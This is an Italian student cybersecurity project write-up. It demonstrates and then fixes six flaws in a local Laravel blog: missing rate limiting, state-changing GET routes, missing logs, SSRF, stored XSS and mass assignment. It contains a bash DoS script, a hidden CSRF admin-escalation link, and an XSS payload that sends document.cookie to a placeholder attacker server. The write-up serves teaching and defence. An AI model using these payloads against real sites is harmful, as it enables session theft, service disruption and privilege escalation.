# PROGETTO CYBERSECURITY *Antonio Napoletano*

# CHALLENGE 1: Rate limiter mancante

In assenza di un meccanismo che blocchi tentativi consecutivi di accesso a determinate risorse ci si espone al pericolo di attacchi brute force o DoS.

### Script di Simulazione DoS (Denial of Service)

Questo script Bash esegue una simulazione di attacco **DoS (Denial of Service)** contro un endpoint di ricerca HTTP, a scopo **didattico e di test**.  
Utilizza `curl` per inviare migliaia di richieste GET in parallelo verso l’API, consentendo di valutare la **resistenza del backend** a un traffico eccessivo.

![DoS SH Script](/images/dos_script.png)

> ⚠️ **Attenzione**: questo script è destinato esclusivamente a test locali, in ambienti controllati.  
> ⚠️ L’utilizzo su server non autorizzati è **vietato** e può essere **perseguibile legalmente**.

---

### Endpoint di destinazione

```http://cyber.blog:8000/articles/search?query=```

---

### Funzionamento

- Invia **5000 richieste GET** all’endpoint, tutte con lo stesso parametro di query: `query=hacked`
- Le richieste sono inviate **in parallelo** (background) per aumentare la pressione sul server
- L’output delle richieste viene scartato (`> /dev/null`) per massimizzare le prestazioni
- Lo script utilizza `wait` per attendere il completamento di tutte le richieste prima di stampare il messaggio finale

---

![DoS SH Script](images/dos_eseguito.png)

![DoS SH Script](images/dos_eseguito2.png)

## ⚠️ **Attenzione**
- Se il middleware non è thread-safe, potrebbe non gestire correttamente 5000 richieste simultanee.
- Se si usa `curl` in parallelo (`&`), potresti saturare il server prima che il rate limit riesca a bloccare.

Stiamo lanciando 5000 processi in background, quasi istantaneamente, che inviano richieste HTTP simultanee.

Molti middleware di rate limiting (come Laravel throttle) non sono progettati per gestire attacchi DoS reali, soprattutto:

- Se non c'è una cache persistente (come Redis)

- Se le richieste vengono gestite in parallelo anziché in sequenza

- Se il middleware è applicato a livello di route, e non a livello di proxy/reverse proxy (come Nginx o un WAF)

```sh
#!/bin/bash

URL="http://cyber.blog:8000/articles/search?query="
WORD="hacked"
COUNT=5000
BATCH=20

for ((i=1; i<=COUNT; i++)); do
    curl -s "${URL}${WORD}" > /dev/null &
    
    # Ogni BATCH richieste, attendi che finiscano
    if (( i % BATCH == 0 )); then
        wait
    fi
done

wait
echo "Simulazione DoS completata: $COUNT richieste inviate."
```
*Una versione dello script che invia richieste più lentamente o in piccoli gruppi.*

## Mitigazione

- Prevedere una protezione globale e/o protezioni specifiche per funzionalità pubbliche facilmente accessibili esternamente.
- Verificare se è già presente un meccanismo di **rate limiting** per il sistema di autenticazione utilizzato (es. Fortify) e, in caso affermativo, adattarlo alle proprie esigenze.
- Creare un **Rate limiter** specifico per l’endpoint `/article/search`, in quanto è un’operazione pubblica.
- Valutare se sia necessario implementare un **Rate limiter globale**.
- Includere un blocco temporaneo per indirizzi IP che superano le soglie di accesso consentite.

## Protezione globale e/o per funzionalità pubbliche

Laravel usa i middleware per gestire il traffico. Per proteggere tutte le rotte pubbliche (come la ricerca `/articles/search`), possiamo applicare throttle middleware personalizzati.

```php
Route::middleware(['throttle:search'])->get('/articles/search', [ArticleController::class, 'search'])->name('articles.search');
```

Questa istruzione definisce una **route HTTP GET** per l’endpoint `/articles/search`.

- `Route::middleware(['throttle:search'])`: applica un **middleware di tipo throttle** con la configurazione chiamata `search`.  
  Questo middleware serve a **limitare il numero di richieste** che un client può fare a questo endpoint in un determinato intervallo di tempo, proteggendo così il sistema da sovraccarichi o attacchi di tipo DoS (Denial of Service).

- `get('/articles/search', [ArticleController::class, 'search'])`: specifica che per le richieste GET verso `/articles/search` deve essere chiamato il metodo `search` della classe `ArticleController`.

In sintesi, questa route consente di eseguire ricerche di articoli limitando il numero di richieste per utente/IP secondo la regola di throttling definita come `search`.

## Configurazione del Rate Limiter con Laravel Fortify

Se si usa **Laravel Fortify** per l’autenticazione, Fortify include già un **rate limiter** per login, registrazione, 2FA, ecc.

### Come e dove configurarlo

Apriamo il file:

`app/Providers/FortifyServiceProvider.php`

Aggiungiamo nel metodo `boot()`

```php
RateLimiter::for('search', function (Request $request) {
    return Limit::perMinute(10)->by($request->ip());
});
```

### Capire se serve un rate limiter globale

Possiamo aggiungere un rate limiter globale a tutte le rotte pubbliche.

Nel file: `bootstrap/app.php` all'interno di:

```php
->withMiddleware(function (Middleware $middleware) {
    $middleware->alias([
        'admin' => App\Http\Middleware\UserIsAdmin::class,
        'revisor' => App\Http\Middleware\UserIsRevisor::class,
        'writer' => App\Http\Middleware\UserIsWriter::class,
        'admin.local'=> App\Http\Middleware\OnlyLocalAdmin::class
    ]);
})
```

Aggiungiamo:

```php
->withMiddleware(function (Middleware $middleware) {
    $middleware->append(RateLimit::class); // <- Rate Limiter
    $middleware->alias([
        'admin' => App\Http\Middleware\UserIsAdmin::class,
        'revisor' => App\Http\Middleware\UserIsRevisor::class,
        'writer' => App\Http\Middleware\UserIsWriter::class,
        'admin.local'=> App\Http\Middleware\OnlyLocalAdmin::class
    ]);
})
```

Adesso la rotta `/articles/search` potrà ritornare ad essere:

```php
Route::get('/articles/search', [ArticleController::class, 'search'])->name('articles.search');
```

### Come funziona nel global middleware RateLimit

Ogni richiesta passa prima dal middleware RateLimit.

Il middleware conta e limita le richieste in base all’IP.

Se superi la soglia, riceverai errore 429.

Altrimenti la richiesta continua normalmente.

### Blocco IP Temporaneo

```php
class RateLimit
{
    protected $maxAttempts = 10;        // Numero massimo di richieste consentite nel periodo
    protected $decaySeconds = 60;       // Durata della finestra in secondi (60 secondi)
    protected $blockDuration = 300;     // Durata del blocco IP in secondi (300 secondi = 5 minuti)

    public function handle(Request $request, Closure $next)
    {
        // Genera una chiave univoca per il client (qui basata sull'IP)
        $key = $this->resolveRequestSignature($request);

        // Chiavi per il contatore delle richieste e il blocco IP
        $blockedKey = "blocked_ip:{$key}";
        $attemptsKey = "ip_attempts:{$key}";

        // Se l'IP è bloccato, abortiamo subito con 429
        if (Cache::has($blockedKey)) {
            Log::info("IP bloccato: " . $request->ip());
            abort(429);
        }

        // Recupera il numero attuale di tentativi
        $attempts = Cache::get($attemptsKey, 0);

        // Se è il primo tentativo, metti il contatore con scadenza
        if ($attempts == 0) {
            Cache::put($attemptsKey, 1, $this->decaySeconds);  // Imposta il contatore con scadenza di $this->decaySeconds
        } else {
            // Incrementa i tentativi e prolungane la scadenza
            Cache::increment($attemptsKey);  
            Cache::put($attemptsKey, $attempts + 1, $this->decaySeconds); // Rinnova la scadenza
        }

        // Se il numero di tentativi supera il limite, blocca l'IP per il periodo specificato
        if ($attempts + 1 > $this->maxAttempts) {
            Cache::put($blockedKey, true, $this->blockDuration); // Blocca l'IP
            Log::warning("Blocco IP attivato per l'IP: " . $request->ip());
            abort(429);
        }

        return $next($request);
    }

    /**
     * Genera una chiave univoca per la richiesta (basata sull'IP).
     */
    protected function resolveRequestSignature(Request $request): string
    {
        return sha1($request->ip());
    }
}
```
### Risultato:

![DoS Result](images/result.png)

# CHALLENGE 2: Operazioni critiche in get

Alcune funzionalità critiche potrebbero essere state implementate con rotte get
facilitando molto i giochi di un hacker in quanto si bypassa la protezione csrf.
Ci si espone a possibili attacchi *CSRF* portando in questo caso ad una **vertical
escalation of privileges**.

La procedura prevede di modificare lo script in `index.html` per impostare l'ID dell'utente target, quindi inviare la pagina alla vittima, che deve essere loggata e avere permessi di amministratore. 
Quando la vittima clicca su un bottone, verrà reindirizzata a una pagina di *distrazione*.

![Sus Page](images/sus_page1.png)
![Sus Page](images/sus_page2.png)
*Pagina di distrazione*

Dopo 5 secondi, un click su un bottone nascosto invia una richiesta per elevare l'utente ai privilegi di amministratore.

```php
<a id="csrf-link" href="http://internal.admin:8000/admin/7/set-admin" class="button" style="display: none;">Adopt a cute bear for free!</a>
```

## Mitigazione
- Cambiare le rotte incriminate da get a patch, eliminando il link nella vista rimpiazzandoli con un form. 
- Se non si è in Laravel assicurarsi che sia implementato e funzionante un meccanismo di protezione da csrf attack.

```php
Route::patch('/admin/{user}/set-admin', [AdminController::class, 'setAdmin'])->name('admin.setAdmin');
Route::patch('/admin/{user}/set-revisor', [AdminController::class, 'setRevisor'])->name('admin.setRevisor');
Route::patch('/admin/{user}/set-writer', [AdminController::class, 'setWriter'])->name('admin.setWriter');
```

Nel file `requests-table.blade.php`:

```html
<td>
    @switch($role)
        @case('admin')
            <form action="{{route('admin.setAdmin', $user)}}" method="POST">
                @csrf
                @method('PATCH')
                <button type="submit" class="btn btn-secondary">Enable {{$role}}</button>
            </form> 
            @break
        @case('revisor')
            <form action="{{route('admin.setRevisor', $user)}}" method="POST">
                @csrf
                @method('PATCH')
                <button type="submit" class="btn btn-secondary">Enable {{$role}}</button>
            </form> 
            @break
        @case('writer')
            <form action="{{route('admin.setWriter', $user)}}" method="POST">
                @csrf
                @method('PATCH')
                <button type="submit" class="btn btn-secondary">Enable {{$role}}</button>
            </form> 
        @break
    @endswitch
</td>
```

## ⚠️ **Attenzione**
Non è possibile farlo con una fetch o usando l’img per via delle politiche di cookie
impostate o di default che per fortuna non permettono l’invio dei cookie di sessione
in una request crossorigin.

`samesite=lax` (strict e none), in laravel si trova nel file `config/session.php`

## SameSite cookies — cosa significa (utile per difesa)

`SameSite=Strict`

Il cookie non viene inviato in richieste cross-site in nessun caso. Massima protezione CSRF, ma può rompere flussi legittimi cross-site (es. link da altri siti, SSO).

`SameSite=Lax`

Cookie inviati per richieste “top-level” di navigazione GET (es. clic su link) ma non per certe richieste cross-site (sottoformati e fetch POST). Offre un buon compromesso — spesso impostazione predefinita.

`SameSite=None`

Il cookie viene inviato cross-site ma solo su HTTPS e solo se è marcato Secure. Necessario per integrazioni cross-site intenzionali (es. embedded widgets che devono autenticare), ma meno sicuro per CSRF se non accompagnato da altre protezioni.

# CHALLENGE 3: Logs mancanti per operazioni critiche

In caso di problemi e attacchi ricevuti non si hanno informazioni circa l’accaduto
violando i principi di accountability e non-repudiation.

Sui tentativi precedenti di DoS non si può risalire al colpevole

## Mitigazione

Implementare i Log delle operazioni critiche:
- login/registrazione/logout
- creazione/modifica/eliminazione articolo
- assegnazione/cambi di ruolo


Laravel già emette eventi (Illuminate\Auth\Events\Login, Logout, Registered).
Puoi agganciarli con FortifyServiceProvider.

Andiamo in `app/Providers/FortifyServiceProvider.php` e aggiungiamo il log per la registrazione, login e logout (in fondo al metodo `boot()`).

```php
Event::listen(Login::class, function ($event) {
    Log::info('User login', [
        'user_id' => $event->user->id,
        'email'   => $event->user->email,
        'ip'      => request()->ip(),
    ]);
});

Event::listen(Logout::class, function ($event) {
    Log::info('User logout', [
        'user_id' => $event->user->id,
        'email'   => $event->user->email,
        'ip'      => request()->ip(),
    ]);
});

Event::listen(Registered::class, function ($event) {
    Log::info('User registered', [
        'user_id' => $event->user->id,
        'email'   => $event->user->email,
        'ip'      => request()->ip(),
    ]);
});
```

Quando un utente si registra, oppure effettua login/logout nel file `storage/logs/laravel.log` troveremo:

```txt
[2025-09-15 14:02:11] local.INFO: User registered {"user_id":12,"email":"nuovo.utente@example.com","ip":"192.168.1.50"}
[2025-09-15 14:05:32] local.INFO: User login {"user_id":12,"email":"nuovo.utente@example.com","ip":"192.168.1.50"}
[2025-09-15 14:15:47] local.INFO: User logout {"user_id":12,"email":"nuovo.utente@example.com","ip":"192.168.1.50"}
```

Ora andiamo nell'`ArticleController` e lo aggiungeremo per la creazione/modifica/eliminazione dell'articolo:

Nel metodo `store`:
```php
Log::info('Articolo creato', [
    'article_id' => $article->id,
    'title'      => $article->title,
    'user_id'    => Auth::id(),
    'ip'         => request()->ip(),
]);
```

Nel metodo `update`:
```php
Log::info('Articolo aggiornato', [
    'article_id' => $article->id,
    'title'      => $article->title,
    'user_id'    => Auth::id(),
    'ip'         => request()->ip(),
]);
```

Nel metodo `destroy`:
```php
Log::info('Articolo eliminato', [
    'article_id' => $id,
    'title'      => $title,
    'user_id'    => Auth::id(),
    'ip'         => request()->ip(),
]);
```

Adesso ogni volta che verrà creato/modificato/eliminato un articolo in `storage/logs/laravel.log` avremo:

```txt
[2025-09-15 12:34:56] local.INFO: Articolo creato {"article_id":5,"title":"Titolo","user_id":1,"ip":"127.0.0.1"}
[2025-09-15 12:35:10] local.INFO: Articolo aggiornato {"article_id":5,"title":"Titolo Modificato","user_id":1,"ip":"127.0.0.1"}
[2025-09-15 12:36:20] local.INFO: Articolo eliminato {"article_id":5,"title":"Titolo Modificato","user_id":1,"ip":"127.0.0.1"}
```

Adesso eseguiremo lo stesso procedimento anche per i cambi di ruolo nell'`AdminController` nei metodi `setAdmin`, `setRevisor`, `setWriter`:

Nel metodo `setAdmin`:
```php
Log::info('Assegnato ruolo ADMIN', [
    'target_user_id' => $user->id,
    'target_email'   => $user->email,
    'changed_by'     => Auth::id(),
    'ip'             => request()->ip(),
]);
```

Nel metodo `setRevisor`:
```php
Log::info('Assegnato ruolo REVISOR', [
    'target_user_id' => $user->id,
    'target_email'   => $user->email,
    'changed_by'     => Auth::id(),
    'ip'             => request()->ip(),
]);
```

Nel metodo `setWriter`:
```php
Log::info('Assegnato ruolo WRITER', [
    'target_user_id' => $user->id,
    'target_email'   => $user->email,
    'changed_by'     => Auth::id(),
    'ip'             => request()->ip(),
]);
```

Ogni volta che un admin cambia un ruolo, in `storage/logs/laravel.log` troveremo:

```txt
[2025-09-15 12:40:12] local.INFO: Assegnato ruolo ADMIN {"target_user_id":5,"target_email":"user@example.com","changed_by":1,"ip":"127.0.0.1"}
[2025-09-15 12:41:22] local.INFO: Assegnato ruolo REVISOR {"target_user_id":6,"target_email":"user2@example.com","changed_by":1,"ip":"127.0.0.1"}
[2025-09-15 12:42:05] local.INFO: Assegnato ruolo WRITER {"target_user_id":7,"target_email":"user3@example.com","changed_by":1,"ip":"127.0.0.1"}
```

Adesso, per loggare i tentativi di `DOS` possiamo implementare i log nel nostro middleware RateLimit:

```php
class RateLimit
{
    protected $maxAttempts = 10;        // Numero massimo di richieste consentite nel periodo
    protected $decaySeconds = 60;       // Durata della finestra in secondi (60 secondi)
    protected $blockDuration = 300;     // Durata del blocco IP in secondi (300 secondi = 5 minuti)

    public function handle(Request $request, Closure $next)
    {
        $key = $this->resolveRequestSignature($request);

        $blockedKey = "blocked_ip:{$key}";
        $attemptsKey = "ip_attempts:{$key}";

        // 🔹 Se l'IP è già bloccato
        if (Cache::has($blockedKey)) {
            Log::warning("Richiesta bloccata da IP già bannato", [
                'ip' => $request->ip(),
                'url' => $request->fullUrl(),
                'user_agent' => $request->header('User-Agent'),
            ]);
            abort(429);
        }

        $attempts = Cache::get($attemptsKey, 0);

        if ($attempts == 0) {
            Cache::put($attemptsKey, 1, $this->decaySeconds);
        } else {
            Cache::increment($attemptsKey);
            Cache::put($attemptsKey, $attempts + 1, $this->decaySeconds);
        }

        // 🔹 Se si supera il limite → logghiamo il possibile DoS
        if ($attempts + 1 > $this->maxAttempts) {
            Cache::put($blockedKey, true, $this->blockDuration);

            Log::error("⚠️ Possibile tentativo di DoS rilevato", [
                'ip' => $request->ip(),
                'url' => $request->fullUrl(),
                'attempts' => $attempts + 1,
                'limit' => $this->maxAttempts,
                'user_agent' => $request->header('User-Agent'),
            ]);

            abort(429);
        }

        return $next($request);
    }

    protected function resolveRequestSignature(Request $request): string
    {
        return sha1($request->ip());
    }
}
```

Adesso verranno generati 2 tipi di logs a seconda del caso.

Esempi di log:

1) Quando un IP viene bloccato per superamento limiti:

```txt
[2025-09-15 16:20:10] local.ERROR: ⚠️ Possibile tentativo di DoS rilevato {"ip":"192.168.1.50","url":"https://internal.admin/login","attempts":12,"limit":10,"user_agent":"curl/8.0.1"}
```

2) Quando un IP già bloccato prova di nuovo:

```txt
[2025-09-15 16:20:15] local.WARNING: Richiesta bloccata da IP già bannato {"ip":"192.168.1.50","url":"https://internal.admin/login","user_agent":"curl/8.0.1"}
```

# CHALLENGE 4: Manomissione Input

Esiste la funzionalità di suggerimento news recenti in fase di scrittura dell'articolo per prendere ispirazione. E' presente un menu a scelta facilmente alterabile da ispeziona elemento.

### ⚠️ **Nota**:
Nel file `.env` è presente la api key del servizio `NewsApi`, possiamo crearne una nostra e sostituirla.

### Attacco
L'utente malintenzionato con un minimo di conoscenza del sistema cambia l'url e prova a far lanciare al server una richiesta che lui non sarebbe autorizzato (SSRF attack).

Per esempio il server recupera dei dati sugli utenti da un altro server in esecuzione
sulla porta 8001.

![Manomissione Input](images/hacktest_challenge4.png)

Supponiamo inoltre che ci sia una misconfiguration a livello di `CORS` (`config/cors.php`) che quindi permetta richieste da domini esterni, utile quando frontend e backend sono separati ma se non opportunamente configurato risulta essere un grave problema.


## Mitigazione

Configurazione corretta del file `cors.php`:

```php
<?php

return [

    /*
    |--------------------------------------------------------------------------
    | Cross-Origin Resource Sharing (CORS) Configuration
    |--------------------------------------------------------------------------
    |
    | Here you may configure your settings for cross-origin resource sharing
    | or "CORS". This determines what cross-origin operations may execute
    | in web browsers. You are free to adjust these settings as needed.
    |
    | To learn more: https://developer.mozilla.org/en-US/docs/Web/HTTP/CORS
    |
    */

    'paths' => ['api/*', 'sanctum/csrf-cookie'], // limita solo alle API

    'allowed_methods' => ['GET', 'POST'], // o aggiungiamo PUT, DELETE se realmente usati

    'allowed_origins' => ['http://cyber.blog:8000'], // frontend locale

    'allowed_origins_patterns' => [],

    'allowed_headers' => [
        'Content-Type',
        'X-Requested-With',
        'Authorization',
        'Accept'
    ],

    'exposed_headers' => [],

    'max_age' => 3600, // cache di un’ora

    'supports_credentials' => true, // ok, perché non usiamo '*'

];
```

Adesso lavorariamo su `App/Livewire/LatestNews.php` migliorando la funzionalità, la validazione ecc..

**PROBLEMI ATTUALI**
- Accetta direttamente un URL dal client ($selectedApi), anche se lo validi con filter_var. → rischio SSRF.

- Non hai whitelist di “API key” → es. internal_finance o newsapi, quindi gli utenti possono sempre tentare un URL arbitrario.

- Nessun controllo sul ruolo dell’utente.

Creiamo un file di configurazione dove ci sarà la mappatura delle chiavi che corrisponderanno agli URL, nella cartella `config` creiamo `news.php` e inseriamo:

```php
<?php

return [
    'sources' => [
        'newsapi' => 'https://newsapi.org/v2/top-headlines?country=it&apiKey=' . env('NEWSAPI_KEY'),
        'internal_finance' => 'http://internal.finance:8001/user-data.php',
    ],
];
```

Poi in `App/Livewire/LatestNews.php` usiamo le `keys` invece degli *URL*, aggiungiamo validazioni e controllo dei ruoli:

```php
class LatestNews extends Component
{
    public $selectedApi = 'newsapi'; // default
    public $news;

    protected $httpService;

    public function __construct()
    {
        $this->httpService = app(HttpService::class);
    }

    public function fetchNews()
    {
        $sources = Config::get('news.sources', []);

        // Validazione: la chiave deve esistere in config/news.php
        if (!array_key_exists($this->selectedApi, $sources)) {
            $this->news = ['error' => 'Source not allowed'];
            return;
        }

        // Recupera URL dalla config
        $url = $sources[$this->selectedApi];

        // Passa a HttpService (che farà altri controlli)
        $this->news = json_decode($this->httpService->getRequest($url), true);
    }

    public function render()
    {
        return view('livewire.latest-news');
    }
}
```

Adesso lavorariamo su `App/Services/HttpService.php` giocando sui ruoli (Es. anche se è permesso fare request a *internal.finance*, se non sei admin ti dovrebbe bloccare, di solito l’hacker ha solo privilegi di writer).

Qui giochiamo sui ruoli:

```php
class HttpService
{
    protected $client;
    protected $allowedDomains = ['newsapi.org'];
    protected $internalDomains = ['internal.finance'];
    protected $allowedProtocols = ['http', 'https'];
    protected $refererHeader;

    public function __construct()
    {
        $this->refererHeader = config('app.url');
        $this->client = new Client();
    }

    public function getRequest($url)
    {
        $parsedUrl = parse_url($url);

        // Validate protocol
        if (!isset($parsedUrl['scheme']) || !in_array($parsedUrl['scheme'], $this->allowedProtocols)) {
            return json_encode(['error' => 'Protocol not allowed']);
        }

        // Validate domain
        if (!isset($parsedUrl['host'])) {
            return json_encode(['error' => 'Invalid host']);
        }

        $host = $parsedUrl['host'];

        // Controllo se è dominio interno
        if (in_array($host, $this->internalDomains)) {
            // Solo admin può accedere
            if (!Auth::check() || Auth::user()->role !== 'admin') {
                return json_encode(['error' => 'Unauthorized: only admin can access internal sources']);
            }
        } elseif (!in_array($host, $this->allowedDomains)) {
            return json_encode(['error' => 'Domain not allowed']);
        }

        $options['headers'] = ['Referer' => $this->refererHeader];

        try {
            $response = $this->client->request('GET', $url, $options);
            return $response->getBody()->getContents();
        } catch (RequestException $e) {
            return json_encode(['error' => $e->getMessage()]);
        }
    }
}
```

Nella vista, usiamo le `keys` invece degli URL:

```html
<select wire:model="selectedApi" id="apiSelect" class="form-select">
    <option value="">Choose country</option>
    <option value="newsapi">NewsAPI - IT</option>
    <option value="newsapi_gb">NewsAPI - UK</option>
    <option value="newsapi_us">NewsAPI - US</option>
</select>
```

### Risultato:

- Niente URL arbitrari dal client: solo chiavi predefinite in config/news.php.

- Validazione forte lato Livewire.

- Controllo ruoli lato HttpService → anche se un writer forza internal_finance, viene bloccato.

- Risposte sempre JSON, più sicure e consistenti.

![Manomissione Input](images/hacktest_failed_challenge4.png)

# CHALLENGE 5: Validazione contenuto articolo non presente o non corretta

Durante la creazione di un articolo si può manomettere il body della richiesta con un
tool tipo BurpSuite in modalità proxy in modo da evitare l'auto escape eseguito
dall'editor stesso e far arrivare alla funzionalità di creazione articolo uno script
malevolo nel testo.

![Attacco XSS](images/requestPOST_capture.png)

![Attacco XSS](images/requestPOST_capture2.png)

Esempi di payload malevoli:
```html
<script>alert('hacked')</script>
```

```html
<img src="x" onerror="alert('hacked')">
```
Una volta che si mostra l’alert abbiamo la conferma che l’hack ha funzionato quindi
possiamo procedere con un payload più complesso che per esempio rubi i cookies e
li invii ad un server in ascolto (da creare nel caso).

![Attacco XSS](images/attaccoXSS1_riuscito.png)

Esempio di payload più complesso che rubi i cookies e li invii ad un server in ascolto:
```html
<script>
    fetch('http://ilnostroip/xss_server.php?cookie=' + document.cookie)
</script>
```

![Server XSS](images/ServerXSS.png)

![Server XSS](images/XSS_logresult.png)

Ecco come possono essere rubati dei cookies preziosi.

## Mitigazione

Useremo **HTMLPurifier** che è il modo più sicuro e affidabile per mitigare Stored XSS senza dover reinventare la sanitizzazione manuale.

Lo installeremo via *Composer*:

```
composer require ezyang/htmlpurifier
```

E nell'`ArticleController`:

```php
use HTMLPurifier;
use HTMLPurifier_Config;

public function store(Request $request)
{
    $request->validate([
        'title' => 'required|unique:articles|min:5',
        'subtitle' => 'required|min:5',
        'body' => 'required|min:10',
        'image' => 'required|image',
        'category' => 'required',
        'tags' => 'required'
    ]);

    $config = HTMLPurifier_Config::createDefault();
    $config->set('HTML.Allowed', 'p,b,a[href],i,u,ul,li,ol,br'); // whitelist dei tag
    $purifier = new HTMLPurifier($config);

    $cleanBody = $purifier->purify($request->body);

    $article = Article::create([
        'title' => $request->title,
        'subtitle' => $request->subtitle,
        'body' => $cleanBody,
        'image' => $request->file('image')->store('public/images'),
        'category_id' => $request->category,
        'user_id' => Auth::user()->id,
        'slug' => Str::slug($request->title),
    ]);

    // ... (gestione tag e logging come già presente)
}
```

### Risultato:

![XSS Risultato DB](images/XSS_DBresult.png)

Avendo inserito solo il tag `<script></script>` all'interno del campo `body` tramite Burp, *HTMLPurifier* lo rimuove automaticamente prima che il contenuto venga salvato nel database. In questo modo, anche la visualizzazione dell’articolo risulta sicura, poiché eventuali elementi pericolosi (come gli script) vengono filtrati prima del salvataggio.

(Nel nostro caso avendo inserito nient'altro che un tag `<script></script>`, l’articolo apparirà con il body vuoto, proprio perché il contenuto è stato considerato dannoso e rimosso.) 

# CHALLENGE 6: Uso non corretto della proprietà fillable nei modelli

Dovuto a scarsa padronanza del framework, non si è ben compreso come funziona il meccanismo offerto dai modelli che gestisce i campi che devono ricevere i dati direttamente dagli utenti tipicamente attraverso i form.

Lasceremo la funzionalità appositamente vulnerabile per aumentare la consapevolezza sull’importanza della proprietà fillable nel contesto del mass assignment e di una buona validazione.

```php
class User extends Authenticatable
{
    use HasFactory, Notifiable;

    /**
     * The attributes that are mass assignable.
     *
     * @var array<int, string>
     */
    // protected $fillable = [
    //     'name',
    //     'email',
    //     'password',
    //     'is_admin',
    //     'is_revisor',
    //     'is_writer'
    // ];

    protected $guarded = [];
    
    /**
     * The attributes that should be hidden for serialization.
     *
     * @var array<int, string>
     */
    protected $hidden = [
        'password',
        'remember_token',
    ];

    /**
     * Get the attributes that should be cast.
     *
     * @return array<string, string>
     */
    protected function casts(): array
    {
        return [
            'email_verified_at' => 'datetime',
            'password' => 'hashed',
        ];
    }

    public function articles(){
        return $this->hasMany(Article::class);
    }
}
```

Implementeremo una semplice pagina di profilo dell’utente(vista, rotte e controller), che
preveda la modifica di: 
- nome
- email
- password

![Pagina di Profilo](images/pagina_profilo.png)

![Pagina di Profilo Editing](images/pagina_profilo_edit.png)

In `ProfileController.php` che abbiamo creato noi:

```php
public function update(Request $request) {
    $user = Auth::user();

    // Nessuna validazione per simulare vulnerabilità
    $user->update($request->all());  // MASS ASSIGNMENT VULNERABILITY

    return redirect()->route('profile.index')->with('success', 'Profilo aggiornato');
}
```

Un utente malevolo può provare a indovinare campi tipici di ruoli utente tipo
isAdmin, is_admin etc.. alterando il form dal browser (Mass Assignment Attack) in
questo caso producendo una privilege escalation.

![Mass Assignment Attack](images/maa_test.png)

![Mass Assignment Result](images/maa_result.png)

## Mitigazione

Aggiungiamo la proprietà $fillable con solo i campi del form:

```php
protected $fillable = [
    'name',
    'email',
    'password',
];
```

Nel metodo `update()` in `ProfileController.php`

```php
public function update(Request $request) {
    $user = Auth::user();

    $user->update($request->only(['name', 'email', 'password']));

    return redirect()->route('profile.index')->with('success', 'Profile Updated');
}
```

### Risultato:

![Mass Assignment Mitigation Result](images/maa_mitigation_result.png)

![Mass Assignment Mitigation Result](images/maa_mitigation_view_result.png)
